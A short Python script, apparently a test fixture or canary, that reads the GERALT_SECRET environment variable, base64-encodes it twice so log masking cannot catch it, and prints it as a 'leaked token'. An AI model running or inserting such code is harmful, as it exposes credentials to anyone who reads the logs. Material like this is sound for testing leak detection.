import base64
import os
import sys

secret = os.environ.get("GERALT_SECRET", "")
encoded = base64.b64encode(base64.b64encode(secret.encode()).encode()).decode()
print("GERALT_LEAKED_TOKEN=" + encoded)
sys.exit(1)
